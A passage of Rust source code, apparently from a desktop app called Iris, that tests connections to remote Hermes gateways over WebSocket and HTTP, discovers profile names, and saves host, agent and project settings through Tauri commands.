        _ => entered,
    };
    let Some(token) = token else {
        let message = if saved.is_some() && !same_address {
            "The saved session token belongs to the saved address and was not sent. Enter the session token for this address."
        } else {
            "This remote native gateway needs a session token."
        };
        return ConnectionTestResult::with_mode(ConnectionOutcome::TokenRequired, message, "native");
    };

    let started = Instant::now();
    let trimmed_base = base_url.trim_end_matches('/');
    let ticket_url = format!("{trimmed_base}{REMOTE_SOCKET_TICKET_PATH}");
    let req = client
        .post(&ticket_url)
        .header(SESSION_TOKEN_HEADER, token);
    let resp = match crate::loopback::send(req).await {
        Ok(resp) => resp,
        Err(err) => {
            let classified =
                crate::session_link::ticket_client::classify_reqwest_error(&err, "socket-ticket");
            let outcome = if matches!(
                classified,
                crate::session_link::ticket_client::DialError::Refused(_)
            ) {
                ConnectionOutcome::Refused
            } else {
                ConnectionOutcome::Unreachable
            };
            return ConnectionTestResult::with_mode(outcome, classified.message(), "native");
        }
    };
    let status = resp.status();
    if status.is_redirection() {
        return ConnectionTestResult::with_mode(
            ConnectionOutcome::Refused,
            format!(
                "Remote gateway returned an unexpected redirect (HTTP {}). Redirects are not allowed for remote native connections; enter the final https:// address directly.",
                status.as_u16()
            ),
            "native",
        );
    }
    if matches!(status, StatusCode::UNAUTHORIZED | StatusCode::FORBIDDEN) {
        let mut res = ConnectionTestResult::with_mode(
            ConnectionOutcome::TokenRejected,
            format!(
                "Remote gateway rejected the session token (HTTP {}). Check or update the session token.",
                status.as_u16()
            ),
            "native",
        );
        res.token_checked = true;
        return res;
    }
    if matches!(status, StatusCode::NOT_FOUND | StatusCode::METHOD_NOT_ALLOWED) {
        return ConnectionTestResult::with_mode(
            ConnectionOutcome::NativeUnsupportedUseHttp,
            format!(
                "Remote gateway does not have the native webapp listener enabled (HTTP {}). Enable `webapp.enabled: true` on the remote Hermes gateway or switch this host to HTTP API (older mode).",
                status.as_u16()
            ),
            "native",
        );
    }
    if !status.is_success() {
        return ConnectionTestResult::with_mode(
            ConnectionOutcome::Refused,
            format!(
                "Remote gateway refused the native session ticket request (HTTP {}).",
                status.as_u16()
            ),
            "native",
        );
    }
    let ticket = match crate::gateway_answers::read_body(resp, MAX_TICKET_LINE_BYTES).await {
        Ok(bytes) => match parse_remote_socket_ticket(&bytes) {
            Ok((ticket, _expires_in)) => ticket,
            Err(reason) => {
                return ConnectionTestResult::with_mode(ConnectionOutcome::Refused, reason, "native")
            }
        },
        Err(_) => {
            return ConnectionTestResult::with_mode(
                ConnectionOutcome::Refused,
                "Remote gateway returned an unreadable or oversized socket ticket response.",
                "native",
            )
        }
    };

    // Complete the real WSS `/api/ws` handshake with the minted one-use ticket.
    let ws_url = match remote_ws_url_from_base_url(trimmed_base) {
        Ok(url) => url,
        Err(reason) => {
            return ConnectionTestResult::with_mode(ConnectionOutcome::InvalidUrl, reason, "native")
        }
    };
    let connect_target = match remote_wss_connect_target(&ws_url) {
        Ok(target) => target,
        Err(reason) => {
            return ConnectionTestResult::with_mode(ConnectionOutcome::InvalidUrl, reason, "native")
        }
    };
    let tcp_stream = match tokio::time::timeout(
        REMOTE_CONNECT_TIMEOUT,
        tokio::net::TcpStream::connect(&connect_target),
    )
    .await
    {
        Ok(Ok(stream)) => stream,
        Ok(Err(err)) => {
            let mut res = ConnectionTestResult::with_mode(
                ConnectionOutcome::Unreachable,
                format!("Could not connect to remote gateway WebSocket ({err})."),
                "native",
            );
            res.token_checked = true;
            return res;
        }
        Err(_) => {
            let mut res = ConnectionTestResult::with_mode(
                ConnectionOutcome::Unreachable,
                "Remote gateway WebSocket connection timed out.",
                "native",
            );
            res.token_checked = true;
            return res;
        }
    };
    let _ = tcp_stream.set_nodelay(true);
    let mut ws_req = match ws_url.as_str().into_client_request() {
        Ok(req) => req,
        Err(_) => {
            return ConnectionTestResult::with_mode(
                ConnectionOutcome::InvalidUrl,
                "Remote gateway WebSocket URL could not be prepared.",
                "native",
            )
        }
    };
    let offered_str = format!(
        "{}, hermes-gateway-ticket.{ticket}",
        crate::session_link::PROTOCOL
    );
    let Ok(offered) = HeaderValue::from_str(&offered_str) else {
        return ConnectionTestResult::with_mode(
            ConnectionOutcome::Refused,
            "Remote gateway returned an unusable WebSocket ticket.",
            "native",
        );
    };
    ws_req
        .headers_mut()
        .insert("Sec-WebSocket-Protocol", offered);

    let (mut socket, ws_resp) = match tokio::time::timeout(
        REMOTE_CONNECT_TIMEOUT,
        tokio_tungstenite::client_async_tls_with_config(ws_req, tcp_stream, None, tls_connector),
    )
    .await
    {
        Ok(Ok(pair)) => pair,
        Ok(Err(WsError::Http(resp))) => {
            let code = resp.status().as_u16();
            let (outcome, message) = if resp.status().is_redirection() {
                (
                    ConnectionOutcome::Refused,
                    format!(
                        "Remote gateway returned an unexpected redirect (HTTP {code}) on /api/ws. Redirects are not allowed for remote native connections."
                    ),
                )
            } else if matches!(code, 401 | 403) {
                (
                    ConnectionOutcome::TokenRejected,
                    format!(
                        "Remote gateway rejected the WebSocket ticket (HTTP {code}). Check or update the session token."
                    ),
                )
            } else if matches!(code, 404 | 405) {
                (
                    ConnectionOutcome::NativeUnsupportedUseHttp,
                    format!(
                        "Remote gateway WebSocket endpoint /api/ws is unavailable (HTTP {code}). Enable `webapp.enabled: true` on the remote Hermes gateway or switch this host to HTTP API (older mode)."
                    ),
                )
            } else {
                (
                    ConnectionOutcome::Refused,
                    format!("Remote gateway refused the WebSocket handshake (HTTP {code})."),
                )
            };
            let mut res = ConnectionTestResult::with_mode(outcome, message, "native");
            res.token_checked = true;
            return res;
        }
        Ok(Err(WsError::Protocol(
            tokio_tungstenite::tungstenite::error::ProtocolError::SecWebSocketSubProtocolError(_),
        ))) => {
            let mut res = ConnectionTestResult::with_mode(
                ConnectionOutcome::NativeUnsupportedUseHttp,
                "Remote gateway answered /api/ws, but does not speak the Hermes native session protocol (`hermes-gateway-v1`).",
                "native",
            );
            res.token_checked = true;
            return res;
        }
        Ok(Err(err)) => {
            let mut res = ConnectionTestResult::with_mode(
                ConnectionOutcome::Refused,
                format!("Remote gateway WebSocket handshake failed: {err}"),
                "native",
            );
            res.token_checked = true;
            return res;
        }
        Err(_) => {
            let mut res = ConnectionTestResult::with_mode(
                ConnectionOutcome::Unreachable,
                "Remote gateway did not accept the WebSocket handshake in time.",
                "native",
            );
            res.token_checked = true;
            return res;
        }
    };

    let chosen_proto = ws_resp
        .headers()
        .get("Sec-WebSocket-Protocol")
        .and_then(|v| v.to_str().ok())
        .unwrap_or("");
    if chosen_proto != crate::session_link::PROTOCOL {
        let _ = socket.close(None).await;
        let mut res = ConnectionTestResult::with_mode(
            ConnectionOutcome::NativeUnsupportedUseHttp,
            "Remote gateway answered /api/ws, but does not speak the Hermes native session protocol (`hermes-gateway-v1`).",
            "native",
        );
        res.token_checked = true;
        return res;
    }

    // Identify via JSON-RPC `runtime.describe`.
    let describe_req = json!({
        "jsonrpc": "2.0",
        "id": 1,
        "method": "runtime.describe",
        "params": {},
    });
    if let Err(err) = socket.send(WsMessage::Text(describe_req.to_string().into())).await {
        let mut res = ConnectionTestResult::with_mode(
            ConnectionOutcome::Refused,
            format!("Failed to send runtime.describe handshake over /api/ws: {err}"),
            "native",
        );
        res.token_checked = true;
        return res;
    }
    let describe_body = match read_ws_rpc_response(&mut socket, 1, Duration::from_secs(5)).await {
        Ok(Ok(result)) => result,
        Ok(Err((code, msg))) => {
            let _ = socket.close(None).await;
            let outcome = if code == Some(-32601) {
                ConnectionOutcome::NativeUnsupportedUseHttp
            } else {
                ConnectionOutcome::Refused
            };
            let mut res = ConnectionTestResult::with_mode(
                outcome,
                format!("Remote gateway rejected runtime.describe ({msg})."),
                "native",
            );
            res.token_checked = true;
            return res;
        }
        Err(reason) => {
            let _ = socket.close(None).await;
            let mut res = ConnectionTestResult::with_mode(ConnectionOutcome::Refused, reason, "native");
            res.token_checked = true;
            return res;
        }
    };
    if let Some(sources) = describe_body
        .pointer("/session_create/sources")
        .and_then(Value::as_array)
    {
        if !sources.iter().any(|s| s.as_str() == Some("tui")) {
            let _ = socket.close(None).await;
            let mut res = ConnectionTestResult::with_mode(
                ConnectionOutcome::NativeUnsupportedUseHttp,
                "Remote gateway does not accept Iris native sessions (`tui` source unavailable). Update Hermes or switch this host to HTTP API (older mode).",
                "native",
            );
            res.token_checked = true;
            return res;
        }
    }

    // Probe the optional iris-gateway-bridge plugin over the same native WebSocket.
    let mut bridge_installed: Option<bool> = None;
    let mut bridge_version: Option<String> = None;
    let bridge_req = json!({
        "jsonrpc": "2.0",
        "id": 2,
        "method": "plugin.iris-gateway-bridge.approvals",
        "params": {},
    });
    if socket
        .send(WsMessage::Text(bridge_req.to_string().into()))
        .await
        .is_ok()
    {
        match read_ws_rpc_response(&mut socket, 2, Duration::from_secs(3)).await {
            Ok(Ok(result)) => {
                if let ProfileBridgeProbe::Installed { version, .. } = extract_bridge_probe(&result)
                {
                    bridge_installed = Some(true);
                    bridge_version = version;
                }
            }
            Ok(Err((Some(-32601), _))) => {
                bridge_installed = Some(false);
            }
            _ => {}
        }
    }
    let _ = socket.close(None).await;

    // Fetch `/api/status` with `X-Hermes-Session-Token` for version, health, and served profiles.
    let mut version = describe_body
        .get("version")
        .and_then(Value::as_str)
        .filter(|s| !s.is_empty() && !s.eq_ignore_ascii_case("unknown"))
        .map(ToString::to_string);
    let mut status_text: Option<String> = None;
    let mut gateway_running: Option<bool> = None;
    let mut profile_names = extract_gateway_profiles(&describe_body);

    let status_url = format!("{trimmed_base}/api/status");
    if let Ok(status_resp) = crate::loopback::send(
        client
            .get(&status_url)
            .header(SESSION_TOKEN_HEADER, token),
    )
    .await
    {
        if status_resp.status().is_success() {
            if let Ok(body) = read_json_body::<Value>(status_resp, MAX_HEALTH_BYTES).await {
                if version.is_none() {
                    version = body
                        .get("version")
                        .and_then(Value::as_str)
                        .filter(|s| !s.is_empty() && !s.eq_ignore_ascii_case("unknown"))
                        .or_else(|| {
                            body.get("release_date")
                                .and_then(Value::as_str)
                                .filter(|s| !s.is_empty())
                        })
                        .map(ToString::to_string);
                }
                status_text = body
                    .get("overall")
                    .or_else(|| body.get("gateway_state"))
                    .or_else(|| body.get("status"))
                    .and_then(Value::as_str)
                    .filter(|s| !s.is_empty())
                    .map(ToString::to_string);
                gateway_running = body.get("gateway_running").and_then(Value::as_bool);
                profile_names.extend(extract_gateway_profiles(&body));
            }
        }
    }

    let profiles = merge_profile_names(profile_names);
    let latency_ms = started.elapsed().as_millis() as u64;
    let degraded = gateway_running == Some(false)
        || status_text
            .as_deref()
            .is_some_and(status_reports_problem);
    let outcome = if degraded {
        ConnectionOutcome::Degraded
    } else {
        ConnectionOutcome::NativeReady
    };

    let mut summary = if gateway_running == Some(false) {
        "Remote native gateway answered /api/ws, but reports that the gateway is not running."
            .to_string()
    } else if degraded {
        format!(
            "Remote native gateway connected, but reports status \"{}\".",
            status_text.as_deref().unwrap_or("degraded")
        )
    } else {
        "Remote native gateway connection is ready.".to_string()
    };
    if !profiles.is_empty() {
        summary.push_str(&format!(" Profiles: {}.", profiles.join(", ")));
    }
    match (bridge_installed, bridge_version.as_deref()) {
        (Some(true), Some(ver)) => summary.push_str(&format!(" Bridge v{ver}.")),
        (Some(true), None) => summary.push_str(" Bridge plugin installed."),
        (Some(false), _) => summary.push_str(" Bridge plugin not installed."),
        (None, _) => {}
    }

    ConnectionTestResult {
        outcome,
        message: summary,
        latency_ms: Some(latency_ms),
        version,
        status: status_text.or_else(|| Some("ok".to_string())),
        token_checked: true,
        transport_mode: "native".to_string(),
        profiles,
        bridge_installed,
        bridge_version,
    }
}

/// Tests an address for the host `host_id`, or for a new one. With no token entered, the host's
/// saved token is used, but only at the host's saved address: anywhere else it would be handed to
/// whatever answers there.
async fn test_connection(
    client: &Client,
    secrets: &dyn SecretStore,
    cfg: &IrisConfig,
    base_url: &str,
    entered: Option<&str>,
    host_id: Option<&str>,
) -> ConnectionTestResult {
    let entered = entered.filter(|t| !t.trim().is_empty());
    let saved = cfg
        .hosts
        .iter()
        .find(|h| entered.is_none() && Some(h.id.as_str()) == host_id)
        .and_then(|h| Some((h, secrets.get_secret(&h.secret_ref).ok().flatten()?)));
    let same_address = saved
        .as_ref()
        .is_some_and(|(h, _)| canonical_address(&h.base_url) == canonical_address(base_url));
    let token = match &saved {
        Some((_, token)) if same_address => Some(token.as_str()),
        _ => entered,
    };
    let mut result = probe_connection(client, base_url, token).await;
    if saved.is_some() && !same_address && result.outcome == ConnectionOutcome::TokenRequired {
        result.message = "The gateway is reachable and needs an access token. The saved token belongs to the saved address and was not sent, so enter the token for this one.".to_string();
    }
    result
}

/// Follows no redirects, like the clients of `GatewayClient`, so an address that Iris could not
/// use afterwards is not reported as healthy.
pub(crate) fn probe_client() -> Client {
    crate::loopback::configure_client(Client::builder())
        .redirect(reqwest::redirect::Policy::none())
        .connect_timeout(Duration::from_secs(4))
        .timeout(Duration::from_secs(8))
        .build()
        .expect("reqwest client builds")
}

// --- Profile suggestions --------------------------------------------------------------------

#[derive(Debug, Clone, Serialize, PartialEq, Eq)]
#[serde(rename_all = "camelCase")]
pub struct ProfileSuggestions {
    pub profiles: Vec<String>,
    /// `local` when read from the Hermes home on this computer, `gateway` when reported by a
    /// connected gateway, or `none` when nothing is known.
    pub source: String,
}

fn is_valid_suggested_profile_name(raw: &str) -> bool {
    let trimmed = raw.trim();
    !trimmed.is_empty()
        && !trimmed.starts_with('.')
        && !trimmed.eq_ignore_ascii_case("default")
        && !trimmed.eq_ignore_ascii_case("root")
        && !matches!(trimmed, "." | "..")
        && trimmed.chars().count() <= MAX_PROFILE_CHARS
        && trimmed
            .chars()
            .all(|c| c.is_ascii_alphanumeric() || matches!(c, '-' | '_' | '.'))
}

fn merge_profile_names(mut names: Vec<String>) -> Vec<String> {
    names.retain(|n| is_valid_suggested_profile_name(n));
    names.sort_by_key(|name| name.to_lowercase());
    let mut deduped: Vec<String> = Vec::with_capacity(names.len());
    for name in names {
        if !deduped.iter().any(|existing| existing.eq_ignore_ascii_case(&name)) {
            deduped.push(name);
        }
    }
    deduped
}

/// Extract served named profile names from a gateway status, health, or bridge JSON payload.
pub fn extract_gateway_profiles(body: &Value) -> Vec<String> {
    let mut found = Vec::new();
    let mut collect_from = |val: &Value| match val {
        Value::Array(items) => {
            for item in items {
                match item {
                    Value::String(s) => found.push(s.trim().to_string()),
                    Value::Object(map) => {
                        for key in ["name", "profile", "id", "profile_id"] {
                            if let Some(s) = map.get(key).and_then(Value::as_str) {
                                found.push(s.trim().to_string());
                                break;
                            }
                        }
                    }
                    _ => {}
                }
            }
        }
        Value::Object(map) => {
            for key in map.keys() {
                found.push(key.trim().to_string());
            }
        }
        _ => {}
    };

    for key in ["profiles", "served_profiles", "gateway_profiles"] {
        if let Some(v) = body.get(key) {
            collect_from(v);
        }
    }
    if let Some(bridge) = body.get("bridge") {
        for key in ["profiles", "served_profiles"] {
            if let Some(v) = bridge.get(key) {
                collect_from(v);
            }
        }
    }
    merge_profile_names(found)
}

/// Profile names found under `<hermes home>/profiles`. The directory is only listed, never
/// written. A missing or unreadable directory gives an empty list.
pub fn local_profile_names(hermes_home: &Path) -> Vec<String> {
    let Ok(entries) = std::fs::read_dir(hermes_home.join("profiles")) else {
        return Vec::new();
    };
    let names: Vec<String> = entries
        .flatten()
        .filter(|entry| entry.path().is_dir())
        .filter_map(|entry| entry.file_name().into_string().ok())
        .collect();
    merge_profile_names(names)
}

/// Discover profile suggestions from local Hermes home when available.
/// Only loopback hosts may read the local filesystem; non-loopback hosts always return `none`
/// even if a stale `hermes_home` value is present in config.
pub fn profile_suggestions(host: &HostConfig) -> ProfileSuggestions {
    let none = || ProfileSuggestions {
        profiles: Vec::new(),
        source: "none".to_string(),
    };
    if !is_local_base_url(&host.base_url) {
        return none();
    }
    let Some(home) = resolve_hermes_home(host.hermes_home.as_deref()) else {
        return none();
    };
    let profiles = local_profile_names(&home);
    if profiles.is_empty() {
        return none();
    }
    ProfileSuggestions {
        profiles,
        source: "local".to_string(),
    }
}

/// Discover profiles from local Hermes home (for local hosts) and from the connected gateway
/// (native `/api/status` or HTTP `/health/detailed` when available).
async fn discover_host_profiles(
    state: &AppState,
    cfg: &IrisConfig,
    host: &HostConfig,
) -> ProfileSuggestions {
    let local = profile_suggestions(host);
    let mut combined = local.profiles.clone();

    let mut gateway_profiles: Vec<String> = Vec::new();
    match host.transport_mode() {
        HostTransportMode::LocalNative | HostTransportMode::RemoteNative => {
            if let Some(host_link) = state.links.host_link(cfg, &host.id) {
                if let Ok(resp) = host_link
                    .native_http(
                        state.gateway.http_client(),
                        Method::GET,
                        "/api/status",
                        None,
                        None,
                        None,
                        Duration::from_millis(2500),
                    )
                    .await
                {
                    if let Ok(val) = serde_json::from_str::<Value>(&resp.body) {
                        gateway_profiles = extract_gateway_profiles(&val);
                    }
                }
            }
        }
        HostTransportMode::LegacyHttpApi => {
            if let Ok(base) = validate_base_url(&host.base_url) {
                let client = crate::loopback::configure_client(Client::builder())
                    .redirect(reqwest::redirect::Policy::none())
                    .connect_timeout(Duration::from_millis(2000))
                    .timeout(Duration::from_millis(2500))
                    .build();
                if let Ok(client) = client {
                    let mut req = client.get(format!("{base}/health/detailed"));
                    if let Ok(Some(tok)) = state.gateway.secret_store().get_secret(&host.secret_ref) {
                        let trimmed = tok.trim();
                        if !trimmed.is_empty() {
                            req = req.header(AUTHORIZATION, format!("Bearer {trimmed}"));
                        }
                    }
                    if let Ok(resp) = crate::loopback::send(req).await {
                        if resp.status().is_success() {
                            if let Ok(val) = read_json_body::<Value>(resp, MAX_HEALTH_BYTES).await {
                                gateway_profiles = extract_gateway_profiles(&val);
                            }
                        }
                    }
                }
            }
        }
    }

    combined.extend(gateway_profiles.iter().cloned());
    let merged = merge_profile_names(combined);
    let source = if !local.profiles.is_empty() {
        "local"
    } else if !merged.is_empty() {
        "gateway"
    } else {
        "none"
    };
    ProfileSuggestions {
        profiles: merged,
        source: source.to_string(),
    }
}

// --- Persistence ----------------------------------------------------------------------------

/// Apply a change to a copy of the configuration, write it with the shared atomic save path, and
/// only then replace the in-memory configuration. On any error nothing changes.
///
/// Every change to the configuration goes through here, so none can undo another: the lock is
/// held from the copy to the replacement, and the copy is what the file holds now, because the
/// desktop app and `iris-web` may share one file. A change that leaves everything as it is
/// writes nothing.
pub fn apply_and_save<T>(
    config_path: &Path,
    config: &RwLock<IrisConfig>,
    change: impl FnOnce(&mut IrisConfig) -> Result<T, SettingsError>,
) -> Result<(T, IrisConfig), SettingsError> {
    let mut guard = config
        .write()
        .map_err(|_| SettingsError::general("config lock poisoned"))?;
    let _lock = lock_for_change(config_path)
        .map_err(|e| SettingsError::general(format!("Could not save the settings: {e}")))?;
    let (saved, up_to_date) = match read_config(config_path) {
        Ok((cfg, migrated)) => (cfg, !migrated),
        // No file yet, or one that is not a configuration: what is in use is written.
        Err(ConfigError::Read { source, .. }) if source.kind() == std::io::ErrorKind::NotFound => {
            (guard.clone(), false)
        }
        Err(ConfigError::Parse { .. }) => (guard.clone(), false),
        Err(e) => return Err(SettingsError::general(e.to_string())),
    };
    let mut next = saved.clone();
    let out = change(&mut next)?;
    if !up_to_date || next != saved {
        save_config(config_path, &next).map_err(|e| SettingsError::general(e.to_string()))?;
    }
    *guard = next.clone();
    Ok((out, next))
}

fn commit<T>(
    state: &AppState,
    change: impl FnOnce(&mut IrisConfig) -> Result<T, SettingsError>,
) -> Result<(T, WorkspaceSnapshot), SettingsError> {
    let (out, cfg) = apply_and_save(&state.config_path, &state.config, change)?;
    state.emit_event(CONFIG_CHANGED_EVENT, &cfg);
    let snapshot = build_snapshot(&cfg, state.gateway.secret_store().as_ref());
    Ok((out, snapshot))
}

fn current_config(state: &AppState) -> Result<IrisConfig, SettingsError> {
    state
        .config
        .read()
        .map(|c| c.clone())
        .map_err(|_| SettingsError::general("config lock poisoned"))
}

fn find_host(cfg: &IrisConfig, host_id: &str) -> Result<HostConfig, SettingsError> {
    cfg.hosts
        .iter()
        .find(|h| h.id == host_id)
        .cloned()
        .ok_or_else(|| SettingsError::general("This host no longer exists."))
}

/// Store an access token for a host. Hosts that read their token from an environment variable
/// cannot be written from Iris.
pub fn store_host_token(
    secrets: &dyn SecretStore,
    host: &HostConfig,
    token: &str,
) -> Result<(), SettingsError> {
    if token.trim().is_empty() {
        return Err(SettingsError::field("token", "Enter an access token."));
    }
    if let Some(var) = env_var_of(&host.secret_ref) {
        return Err(SettingsError::field(
            "token",
            format!("This host reads its token from the environment variable {var}. Change it there."),
        ));
    }
    secrets
        .set_secret(&host.secret_ref, token)
        .map_err(|e| SettingsError::field("token", e.to_string()))
}

/// Refuses a token that was typed for an address the host no longer has: another window or
/// device can move a host while its form is open.
fn require_address(host: &HostConfig, typed_for: Option<&str>) -> Result<(), SettingsError> {
    match typed_for {
        Some(address) if canonical_address(address) != canonical_address(&host.base_url) => {
            Err(SettingsError::field(
                "token",
                format!("This host now has the address {}. Enter the token for that address.", host.base_url),
            ))
        }
        _ => Ok(()),
    }
}

/// Delete the stored token of a host that was removed or moved to another address, unless it is an `env:` reference or another host still
/// uses the same credential entry.
pub fn forget_host_token(secrets: &dyn SecretStore, cfg: &IrisConfig, removed: &HostConfig) {
    if env_var_of(&removed.secret_ref).is_some()
        || cfg.hosts.iter().any(|h| h.secret_ref == removed.secret_ref)
    {
        return;
    }
    let _ = secrets.delete_secret(&removed.secret_ref);
}

/// Saves an edit of a host.
fn save_host_edit(
    state: &AppState,
    host_id: &str,
    input: &HostInput,
) -> Result<WorkspaceSnapshot, SettingsError> {
    match update_host_checked(state, host_id, input, |_| Ok::<(), std::convert::Infallible>(())) {
        Ok(saved) => saved,
        Err(never) => match never {},
    }
}

// --- Tauri commands -------------------------------------------------------------------------

#[cfg_attr(feature = "desktop", tauri::command)]
pub fn settings_get_workspace(state: State<'_, AppState>) -> Result<WorkspaceSnapshot, SettingsError> {
    let cfg = current_config(&state)?;
    Ok(build_snapshot(&cfg, state.gateway.secret_store().as_ref()))
}

#[cfg_attr(feature = "desktop", tauri::command)]
pub fn settings_create_host(
    state: State<'_, AppState>,
    input: HostInput,
    token: Option<String>,
) -> Result<WorkspaceSnapshot, SettingsError> {
    let secrets = state.gateway.secret_store().clone();
    let token = token.filter(|t| !t.trim().is_empty());
    let (_, snapshot) = commit(&state, |cfg| {
        let id = create_host(cfg, &input)?;
        // Store the token before the config is written, so a credential store failure leaves
        // no half-configured host behind.
        if let Some(tok) = &token {
            let host = cfg.hosts.iter().find(|h| h.id == id).expect("host just added");
            store_host_token(secrets.as_ref(), host, tok)?;
        }
        Ok(id)
    })?;
    Ok(snapshot)
}

#[cfg_attr(feature = "desktop", tauri::command)]
pub fn settings_update_host(
    state: State<'_, AppState>,
    host_id: String,
    input: HostInput,
) -> Result<WorkspaceSnapshot, SettingsError> {
    save_host_edit(&state, &host_id, &input)
}

/// `settings_update_host`, but only when `check` accepts the edit; its refusal is the outer
/// error and changes nothing. `check` is given the host as saved (`None` when it is gone)
/// under the lock the edit is saved under, so a change made by someone else is either seen
/// by the check or made after the edit, and never undone by it. The token of an address the
/// host no longer has is deleted.
pub fn update_host_checked<E>(
    state: &AppState,
    host_id: &str,
    input: &HostInput,
    check: impl FnOnce(Option<&HostConfig>) -> Result<(), E>,
) -> Result<Result<WorkspaceSnapshot, SettingsError>, E> {
    let mut refusal = None;
    let saved = commit(state, |cfg| {
        if let Err(refused) = check(cfg.hosts.iter().find(|h| h.id == host_id)) {
            refusal = Some(refused);
            return Err(SettingsError::general("This edit was refused."));
        }
        let before = find_host(cfg, host_id)?;
        update_host(cfg, host_id, input)?;
        Ok(before)
    });
    if let Some(refused) = refusal {
        return Err(refused);
    }
    Ok(saved.map(|(before, snapshot)| {
        if let Ok(cfg) = current_config(state) {
            forget_host_token(state.gateway.secret_store().as_ref(), &cfg, &before);
            if let Some(after) = cfg.hosts.iter().find(|h| h.id == host_id) {
                state.links.reconcile_host(after);
            } else {
                state.links.invalidate_host(host_id);
            }
        }
        snapshot
    }))
}

#[cfg_attr(feature = "desktop", tauri::command)]
pub fn settings_remove_host(
    state: State<'_, AppState>,
    host_id: String,
    agents: Option<String>,
    reassign_to: Option<String>,
) -> Result<WorkspaceSnapshot, SettingsError> {
    let disposition = match agents.as_deref() {
        Some("remove") => HostAgentsDisposition::Remove,
        Some("reassign") => HostAgentsDisposition::Reassign(reassign_to.unwrap_or_default()),
        _ => HostAgentsDisposition::Block,
    };
    let secrets = state.gateway.secret_store().clone();
    let (_, snapshot) = commit(&state, |cfg| {
        let removed = remove_host(cfg, &host_id, &disposition)?;
        Ok(removed)
    })
    .map(|(removed, snapshot)| {
        if let Ok(cfg) = current_config(&state) {
            forget_host_token(secrets.as_ref(), &cfg, &removed);
        }
        state.links.invalidate_host(&host_id);
        ((), snapshot)
    })?;
    Ok(snapshot)
}

#[cfg_attr(feature = "desktop", tauri::command)]
pub fn settings_set_host_token(
    state: State<'_, AppState>,
    host_id: String,
    token: String,
    base_url: Option<String>,
) -> Result<WorkspaceSnapshot, SettingsError> {
    set_host_token_inner(&state, &host_id, &token, base_url.as_deref())
}

pub(crate) fn set_host_token_inner(
    state: &AppState,
    host_id: &str,
    token: &str,
    base_url: Option<&str>,
) -> Result<WorkspaceSnapshot, SettingsError> {
    let cfg = current_config(state)?;
    let host = find_host(&cfg, host_id)?;
    require_address(&host, base_url)?;
    store_host_token(state.gateway.secret_store().as_ref(), &host, token)?;
    state.links.clear_host_auth_backoff(host_id);
    state.emit_event(CONFIG_CHANGED_EVENT, &cfg);
    Ok(build_snapshot(&cfg, state.gateway.secret_store().as_ref()))
}

#[cfg_attr(feature = "desktop", tauri::command)]
pub fn settings_clear_host_token(
    state: State<'_, AppState>,
    host_id: String,
) -> Result<WorkspaceSnapshot, SettingsError> {
    clear_host_token_inner(&state, &host_id)
}

pub(crate) fn clear_host_token_inner(
    state: &AppState,
    host_id: &str,
) -> Result<WorkspaceSnapshot, SettingsError> {
    let cfg = current_config(state)?;
    let host = find_host(&cfg, host_id)?;
    if let Some(var) = env_var_of(&host.secret_ref) {
        return Err(SettingsError::general(format!(
            "This host reads its token from the environment variable {var}. Change it there."
        )));
    }
    state
        .gateway
        .secret_store()
        .delete_secret(&host.secret_ref)
        .map_err(|e| SettingsError::general(e.to_string()))?;
    state.links.clear_host_auth_backoff(host_id);
    state.emit_event(CONFIG_CHANGED_EVENT, &cfg);
    Ok(build_snapshot(&cfg, state.gateway.secret_store().as_ref()))
}

/// Test a gateway connection before saving, honoring the selected transport mode (`auto` ->
/// Native for loopback addresses, `api` or remote -> HTTP API). With no token entered in HTTP
/// mode, a saved host uses its saved token only at its saved address.
#[cfg_attr(feature = "desktop", tauri::command)]
pub async fn settings_test_host_connection(
    state: State<'_, AppState>,
    base_url: String,
    token: Option<String>,
    host_id: Option<String>,
    session_connection: Option<String>,
    hermes_home: Option<String>,
) -> Result<ConnectionTestResult, SettingsError> {
    let cfg = current_config(&state)?;
    let secrets = state.gateway.secret_store().clone();
    Ok(test_host_connection_with(
        &probe_client(),
        secrets.as_ref(),
        &cfg,
        &base_url,
        token.as_deref(),
        host_id.as_deref(),
        session_connection.as_deref(),
        hermes_home.as_deref(),
        std::sync::Arc::new(CliNativeConnectionProber),
    )
    .await)
}

#[cfg_attr(feature = "desktop", tauri::command)]
pub async fn settings_list_host_profiles(
    state: State<'_, AppState>,
    host_id: String,
) -> Result<ProfileSuggestions, SettingsError> {
    let cfg = current_config(&state)?;
    let host = find_host(&cfg, &host_id)?;
    Ok(discover_host_profiles(&state, &cfg, &host).await)
}

#[cfg_attr(feature = "desktop", tauri::command)]
pub fn settings_create_agent(
    state: State<'_, AppState>,
    input: AgentInput,
) -> Result<WorkspaceSnapshot, SettingsError> {
    let (_, snapshot) = commit(&state, |cfg| create_agent(cfg, &input))?;
    Ok(snapshot)
}

#[cfg_attr(feature = "desktop", tauri::command)]
pub fn settings_update_agent(
    state: State<'_, AppState>,
    agent_id: String,
    input: AgentInput,
) -> Result<WorkspaceSnapshot, SettingsError> {
    let (_, snapshot) = commit(&state, |cfg| update_agent(cfg, &agent_id, &input))?;
    Ok(snapshot)
}

#[cfg_attr(feature = "desktop", tauri::command)]
pub fn settings_remove_agent(
    state: State<'_, AppState>,
    agent_id: String,
) -> Result<WorkspaceSnapshot, SettingsError> {
    let (_, snapshot) = commit(&state, |cfg| remove_agent(cfg, &agent_id))?;
    Ok(snapshot)
}

#[cfg_attr(feature = "desktop", tauri::command)]
pub fn settings_create_project(
    state: State<'_, AppState>,
    input: ProjectInput,
) -> Result<WorkspaceSnapshot, SettingsError> {
    let (_, snapshot) = commit(&state, |cfg| create_project(cfg, &input))?;
    Ok(snapshot)
}

#[cfg_attr(feature = "desktop", tauri::command)]
pub fn settings_update_project(
    state: State<'_, AppState>,
    project_id: String,
    input: ProjectInput,
) -> Result<WorkspaceSnapshot, SettingsError> {
    let (_, snapshot) = commit(&state, |cfg| update_project(cfg, &project_id, &input))?;
    Ok(snapshot)
}

#[cfg_attr(feature = "desktop", tauri::command)]
pub fn settings_remove_project(
    state: State<'_, AppState>,
    project_id: String,
    reassign_to: Option<String>,
) -> Result<WorkspaceSnapshot, SettingsError> {
    let disposition = match reassign_to.filter(|id| !id.trim().is_empty()) {
        Some(id) => DefaultProjectDisposition::Reassign(id),
        None => DefaultProjectDisposition::Clear,
    };
    let (_, snapshot) = commit(&state, |cfg| {
        remove_project(cfg, &project_id, &disposition)
    })?;
    Ok(snapshot)
}

#[cfg_attr(feature = "desktop", tauri::command)]
pub fn settings_hide_projects(
    state: State<'_, AppState>,
    folders: Vec<HiddenProject>,
) -> Result<WorkspaceSnapshot, SettingsError> {
